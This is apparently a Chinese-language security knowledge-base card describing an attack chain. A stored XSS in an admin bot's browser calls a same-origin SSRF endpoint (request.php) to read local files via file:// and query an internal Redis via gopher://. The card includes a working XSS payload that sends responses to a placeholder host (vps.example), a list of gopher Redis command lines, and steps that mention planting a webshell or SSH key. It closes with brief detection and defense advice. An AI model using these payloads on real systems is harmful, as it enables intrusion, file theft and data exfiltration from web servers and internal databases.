---
id: web-generic-ssrf-stored-xss-admin-xhr-same-origin-url-fetch-gopher-redis
title: 存储型 XSS 借管理员浏览器打同源 URL 抓取接口：XHR 调站内 request.php 的 url 参数 SSRF，file:// 读文件并用 gopher 打内网 Redis
type: scenario
domain: web
path: web/generic/ssrf
technique: xss-admin-browser-same-origin-ssrf-file-gopher-redis
tags:
- xss
- ssrf
- gopher
- redis
- file-scheme
- admin-bot
- same-origin
- chained
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1362
  verified_at: '2026-12-18T14:46:48+08:00'
  notes: 已对照原文全文及全部31张图片核对：图19 Admin only allowed from localhost，图20-21 PhantomJS 管理员 bot 访问 read.php 触发 XSS 外带 innerHTML，图22-23 base64 解出 request.php POST 表单 name=url，图24-25 XHR POST url=file:///etc/passwd 与 file:///var/www/html/config.php 读到 REDIS_PORT 25566，图26-31 gopher info/key */get(WRONGTYPE)/type(list)/LLEN(53)/LRANGE 全部逐图一致，卡片把外带域名与 IP 换成 vps 占位，无出处信息与题目名；原文 2.4.2/3.0.6 仅为实例版本，未设 affected_versions 正确；dedup 首位候选 xhr-localhost-ip-allowlist-bypass-rce 为直打本机命令执行端点，本卡为同源 URL 抓取接口 SSRF→file/gopher→Redis，链路不同，保留成立。
url: /docs/web/generic/ssrf/web-generic-ssrf-stored-xss-admin-xhr-same-origin-url-fetch-gopher-redis/
draft: false
kb_aliases:
- XSS 转 SSRF
- 同源 XHR 打 SSRF 接口
- request.php url 参数 SSRF
- gopher 打内网 Redis
- 管理员浏览器内网探测
- XSS 盲打内网 Redis
---

## 一句话结论

站内存在只有管理员/本机能访问的同源 URL 抓取功能（如 `POST /request.php` 的 `url` 参数由服务端 curl 抓取）时，把存储型 XSS 放到管理员会浏览的页面：XSS 里用同源 XHR POST `url=file:///etc/passwd` 读本地文件，或 `url=gopher://127.0.0.1:<port>/_...` 打内网 Redis（`info`/`key *`/`get` 报 WRONGTYPE 后改用 `type`/`LLEN`/`LRANGE` 读列表键），再用 `document.location='http://<vps>?'+btoa(xmlhttp.responseText)` 外带响应。

## 原理

- XSS 在管理员浏览器（位于内网/带管理员会话）里执行；XHR 发往同源的 `request.php`，浏览器自动带上管理员的 Cookie，且请求源地址是浏览器所在主机——绕过了直接访问该接口所需的登录与“仅本机/内网可访问”限制。
- `request.php` 把 `url` 参数交给服务端 curl 抓取，形成 SSRF：支持 `file://` 时直接读 `/etc/passwd`、`config.php` 等本地文件；支持 `gopher://` 时可向内网 Redis 发任意命令（inline 协议即可）。
- 外带：把 `xmlhttp.responseText` base64 后塞进 `document.location='http://vps/?'+btoa(...)`，VPS 日志即可还原响应内容（避免跨域读响应限制与字符集问题）。
- gopher 里的空格要双重编码：XHR body 是 `application/x-www-form-urlencoded`，服务端先做一次 URL 解码，因此写 `%2520` 才能让解析 URL 时剩余 `%20` 再被还原为空格（如 `url=gopher://127.0.0.1:25566/_get%2520flag`）。
- Redis 读数据时命令与类型相关：`get flag` 返回 `WRONGTYPE` 说明键不是 string；`type flag` 显示 `list`；`LLEN flag` 取长度；`LRANGE flag 0 <len>` 取全部元素——每个命令都是各自一条 gopher 请求。

## 触发条件

- 存在存储型 XSS 且会由管理员（或后台 bot）浏览触发。
- 站内有同源 URL 抓取/请求功能（如 `request.php`），且服务端 curl 允许 `file://` / `gopher://`。
- 目标的 Redis 等内网服务监听在 127.0.0.1 且无认证（或口令已知）。
- 有外带通道（VPS/ceye 等）可接收 `document.location` 请求。

## 利用步骤

1. 在可存储处提交 XSS，先用 payload 把管理员页面源码/表单外带（`btoa(document.body.innerHTML)`）以发现同源接口与参数名（如 `request.php` 的 `url` 参数）。
2. 用 XHR 同源 POST：`request.php` `url=file:///etc/passwd`，响应经 `document.location='http://vps?'+btoa(resp)` 外带，确认 SSRF 与 file 协议可读。
3. 读关键文件（如 `config.php`）拿到内网 Redis 端口/口令线索。
4. 用 `url=gopher://127.0.0.1:<port>/_info` 读 Redis 信息；`_key%2520*` 列键；`_get%2520<key>` 读 string 键；WRONGTYPE 时用 `_type%2520<key>`、`_LLEN%2520<key>`、`_LRANGE%2520<key>%25200%2520<len>`。
5. 按需进一步写 webshell/公钥（相同 gopher 入口）。

## PoC

```html
<img src=""onerror="
xmlhttp=new XMLHttpRequest();
xmlhttp.onreadystatechange=function(){
 if (xmlhttp.readyState==4 && xmlhttp.status==200){
   document.location='http://vps.example/?'+btoa(xmlhttp.responseText);
 }
}
xmlhttp.open('POST','request.php',true);
xmlhttp.setRequestHeader('Content-type','application/x-www-form-urlencoded');
xmlhttp.send('url=file:///etc/passwd');
">
```

```text
url=gopher://127.0.0.1:25566/_info
url=gopher://127.0.0.1:25566/_key%2520*
url=gopher://127.0.0.1:25566/_get%2520flag      -> WRONGTYPE
url=gopher://127.0.0.1:25566/_type%2520flag     -> list
url=gopher://127.0.0.1:25566/_LLEN%2520flag
url=gopher://127.0.0.1:25566/_LRANGE%2520flag%25200%252053
```

## 变体与关联

- 关联：XSS 借 XHR 打 localhost 管理端点 [[web-generic-xss-xhr-localhost-ip-allowlist-bypass-rce]]；管理员页面源码外带发现隐藏接口 [[web-generic-xss-admin-bot-page-source-html-comment-hidden-api-discovery]]。
- SSRF 打 Redis 协议细节：[[web-generic-ssrf-redis-inline-protocol-crlf]]（inline/gopher/CRLF）、[[pentest-initial-access-redis-resp-bulk-payload-gopher-encoding]]（RESP 与二次编码）、[[web-generic-ssrf-gopher-staged-redis-master-slave-module-rce]]（主从复制 RCE）。
- 变体：外带方式换 `fetch`/`Image().src`；curl 只允许 http 时用 302/字典协议等替代（见 ssrf 目录其它卡）；同源 XHR 加 `withCredentials` 影响不大（同源默认带 cookie）。

## 检测与防御

- 检测：审计站内 URL 抓取接口是否允许 `file://`/`gopher://`、是否校验协议与目标 IP 白名单；日志中出现 `gopher://127.0.0.1`/`file://` 的 `url` 参数请求；管理员页面出现向外的 `document.location`/`fetch` 外带。
- 防御：SSRF 接口按协议+目标地址白名单校验、禁止内网/回环；对存储输入做 HTML 上下文编码/sanitizer（修复 XSS）；Redis 设认证并仅监听内网；CSP 限制外连。
